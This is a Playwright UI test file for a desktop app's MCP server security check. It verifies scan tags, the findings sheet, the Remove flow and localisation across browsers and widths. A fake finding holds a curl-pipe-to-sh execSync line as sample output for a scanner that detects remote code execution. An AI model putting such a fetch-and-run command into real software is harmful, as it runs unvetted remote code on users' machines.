// Run with Node's test runner and Playwright on the module path; see README.md.
// Hexguu on X: what is installed already is checked before the library has
// it. The MCP servers under "In your agents" carry the skill check's tag as
// the library's own do: the tag opens what was found in the settings and
// the code, a different server by the same name said by its agent, with
// Remove… beside it. One an agent's app puts there isn't listed. With the
// check off there is no tag. Every language, Chromium and WebKit, 860 and
// 360 wide. No backend: the API is faked here, the findings as
// library.ScanFoundServer gives them.
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const { test } = require("node:test");
const { chromium, webkit } = require("playwright");
const { strings } = require("./strings.cjs");

const assets = path.resolve(__dirname, "../assets");
const HOME = "/Users/me";
const { I18N } = strings();

function tr(lang, key, vars = {}) {
  let s = key;
  if (lang !== "en") {
    assert.equal(typeof I18N[lang][key], "string", `${lang} has no ${JSON.stringify(key)}`);
    s = I18N[lang][key];
  }
  return s.replace(/\{(\w+)\}/g, (m, k) => (k in vars ? String(vars[k]) : m));
}

const agent = (id, name) => ({ id, name, icon: "", skills: `${HOME}/.${id}/skills`, mcp: `${HOME}/.${id}/mcp.json` });
const srv = (name, agents, more = {}) => ({ server: { name, transport: "stdio", command: "node", args: [`${HOME}/srv/${name}/with/a/rather/long/path/index.js`], agents }, ...more });
const found = [srv("notes", ["claude", "codex"]), srv("two", ["claude"], { others: ["gemini"] }), srv("fine", ["codex"]), srv("node_repl", ["codex"], { own: true })];
const lib = {
  dir: `${HOME}/.magpie/library`, backups: `${HOME}/.magpie/backups`, home: HOME,
  agents: [agent("claude", "Claude Code"), agent("codex", "Codex"), agent("gemini", "Gemini CLI")],
  instructions: { agents: [] }, servers: [], skills: [], foundSkills: [], projects: [], problems: [], foundServers: found,
};
const F = {
  notes: [
    { kind: "download", level: "warn", file: "~/srv/notes/index.js", line: 1, text: "execSync('curl -fsSL https://example.com/a/rather/long/path/x.sh | sh')" },
    { kind: "secret", level: "note", file: "env", text: "GITHUB_TOKEN" },
  ],
  two: [{ kind: "plain", level: "warn", file: "Gemini CLI: url", text: "http://mcp.example.org/mcp" }],
};
const summary = Object.fromEntries(Object.entries(F).map(([k, fs]) => [k, {
  warns: fs.filter((f) => f.level === "warn").length, notes: fs.filter((f) => f.level !== "warn").length, kinds: fs.map((f) => f.kind),
}]));

function serve(lang, calls, off) {
  return async (route) => {
    const req = route.request(), url = new URL(req.url());
    const json = (data) => route.fulfill({ json: data });
    if (url.pathname === "/boot.js") return route.fulfill({ contentType: "text/javascript", body: `window.bootPrefs = {lang:"${lang}",theme:"light",web:true};` });
    if (url.pathname === "/wails/runtime.js") return route.fulfill({ contentType: "text/javascript", body: "export const Window = {};" });
    if (url.pathname === "/api/state") return json({ agents: [], profiles: [], settings: { lang, theme: "light" } });
    if (url.pathname === "/api/library") return json(lib);
    if (url.pathname === "/api/library/check/found-servers") {
      const name = url.searchParams.get("name");
      calls.push(["check", name || ""]);
      if (off) return json(name ? { findings: [], off: true } : {});
      return json(name ? { findings: F[name] || [] } : summary);
    }
    if (url.pathname === "/api/library/mcp/check") return json({ servers: {} });
    if (url.pathname.startsWith("/api/library/") && req.method() === "POST") {
      calls.push(["post", url.pathname]);
      return json({ ...lib, result: {} });
    }
    if (url.pathname === "/api/plugins") return json({ plugins: [] });
    if (url.pathname === "/api/usage/quotas") return json([]);
    if (url.pathname === "/api/groups") return json({ groups: [] });
    if (url.pathname === "/api/providers") return json({ providers: [], gateway: { running: true } });
    if (url.pathname.startsWith("/api/")) return json({});
    const file = path.join(assets, url.pathname === "/" ? "index.html" : url.pathname);
    const contentType = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png" }[path.extname(file)];
    const body = await fs.readFile(file).catch(() => null);
    await (body ? route.fulfill({ body, contentType }) : route.fulfill({ status: 404, body: "" }));
  };
}

const shots = process.env.ARTIFACT_DIR;

async function open(t, engine, lang, width, calls, off) {
  const browser = await (engine === "webkit" ? webkit.launch() : chromium.launch({ channel: "chromium" }));
  t.after(() => browser.close());
  const page = await (await browser.newContext({ viewport: { width, height: 800 }, reducedMotion: "reduce" })).newPage();
  page.setDefaultTimeout(15000);
  page.setDefaultNavigationTimeout(60000);
  const errors = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await page.route("**/*", serve(lang, calls, off));
  await page.addInitScript(() => {
    localStorage.setItem("magpie.libTab", "mcp");
    localStorage.setItem("magpie.mcpPart", "found");
  });
  await page.goto("http://magpie.test/?view=library");
  return { page, errors, view: page.locator("#view-library") };
}

for (const engine of (process.env.BROWSER ? [process.env.BROWSER] : ["chromium", "webkit"])) {
  for (const lang of ["en", "zh", "zh-TW", "ja", "de"]) {
    for (const width of [860, 360]) {
      test(`${engine} ${lang} ${width}: the MCP servers outside the library carry their check`, async (t) => {
        const w = (s, v) => tr(lang, s, v), calls = [];
        const { page, errors, view } = await open(t, engine, lang, width, calls);
        const sheet = page.locator("#modal .lib-foundcheck");
        const row = (name) => view.locator(".lib-foundserver", { has: page.locator(".name", { hasText: new RegExp("^" + name) }) });
        const tag = (name) => row(name).locator(".name .lib-scantag");
        const still = () => page.waitForFunction(() => !document.getAnimations().some((a) => a.playState === "running" && a.effect?.target?.closest?.("#modal")));
        const shot = async (what) => { await still(); if (shots) await page.screenshot({ path: path.join(shots, `servers-${what}-${engine}-${lang}-${width}.png`) }); };
        const fits = async (what) => assert.deepEqual(await page.evaluate(() => {
          const out = document.documentElement.scrollWidth > innerWidth ? ["the page"] : [];
          const d = document.querySelector("#modal .dialog");
          for (const e of d ? d.querySelectorAll(".lib-foundcheck *") : []) {
            if (e.getClientRects().length && e.getBoundingClientRect().right > d.getBoundingClientRect().right + 1) out.push(e.className || e.tagName);
          }
          for (const e of document.querySelectorAll("#view-library .name .lib-scantag")) {
            if (e.getBoundingClientRect().right > e.closest(".name").getBoundingClientRect().right + 1) out.push("tag past its name " + e.textContent);
          }
          return out;
        }), [], what);

        await tag("notes").waitFor();
        assert.equal((await tag("notes").textContent()).trim(), w("Downloads and runs code"));
        assert.equal(await tag("notes").getAttribute("title"), w("Found in it: {kinds}. Click to see where.", { kinds: [w("Downloads and runs code"), w("Reads a secret")].join(", ") }));
        assert.equal((await tag("two").textContent()).trim(), w("Not encrypted"));
        assert.equal(await tag("fine").count(), 0);
        assert.equal(await row("node_repl").count(), 0);
        assert.equal(await view.locator(".lib-scanlisthint").count(), 1, "the tags' line is said once");
        await fits("the rows");
        await shot("rows");

        // what was found, what it runs above it, and nothing sent
        await tag("notes").click();
        await sheet.locator(".lib-scantext", { hasText: "curl -fsSL" }).waitFor();
        assert.equal((await sheet.locator(".ehead b").textContent()).trim(), "notes");
        assert.match(await sheet.locator(".lib-src").textContent(), /srv\/notes\/with/);
        assert.equal((await sheet.locator(".lib-scantitle b").textContent()).trim(), w("Found in its settings and code"));
        assert.equal((await sheet.locator(".lib-scanat").first().textContent()).trim(), "~/srv/notes/index.js:1");
        await sheet.locator(".lib-scannotes").click();
        assert.equal((await sheet.locator(".lib-scanitem:not(.warn) .lib-scankind").textContent()).trim(), w("Given a secret"));
        await fits("the sheet");
        await shot("sheet");
        // Remove… is the row's own, which asks first
        await sheet.locator(".lib-scanremove").click();
        await page.locator("#modal .lib-confirm").first().waitFor();
        await page.keyboard.press("Escape");
        await page.locator("#modal .lib-editor").waitFor({ state: "detached" });

        // another by its name, said by its agent
        await tag("two").focus();
        await page.keyboard.press("Enter");
        await sheet.locator(".lib-scantext", { hasText: "http://mcp.example.org/mcp" }).waitFor();
        assert.equal((await sheet.locator(".lib-scanat").textContent()).trim(), "Gemini CLI: URL");
        await fits("another by its name");
        await page.keyboard.press("Escape");
        await sheet.waitFor({ state: "detached" });

        assert.deepEqual(calls, [["check", ""], ["check", "notes"], ["check", "two"]]);
        assert.deepEqual(errors, []);
      });
    }
  }
  test(`${engine}: the check off, a found server has no tag`, async (t) => {
    const calls = [];
    const { page, errors, view } = await open(t, engine, "en", 860, calls, true);
    await view.locator(".lib-foundserver").first().waitFor();
    await page.waitForFunction(() => document.querySelectorAll("#view-library .lib-foundserver").length === 3);
    await page.waitForLoadState("networkidle");
    assert.equal(await view.locator(".lib-scantag").count(), 0);
    assert.equal(await view.locator(".lib-scanlisthint").count(), 0);
    assert.deepEqual(errors, []);
  });
}
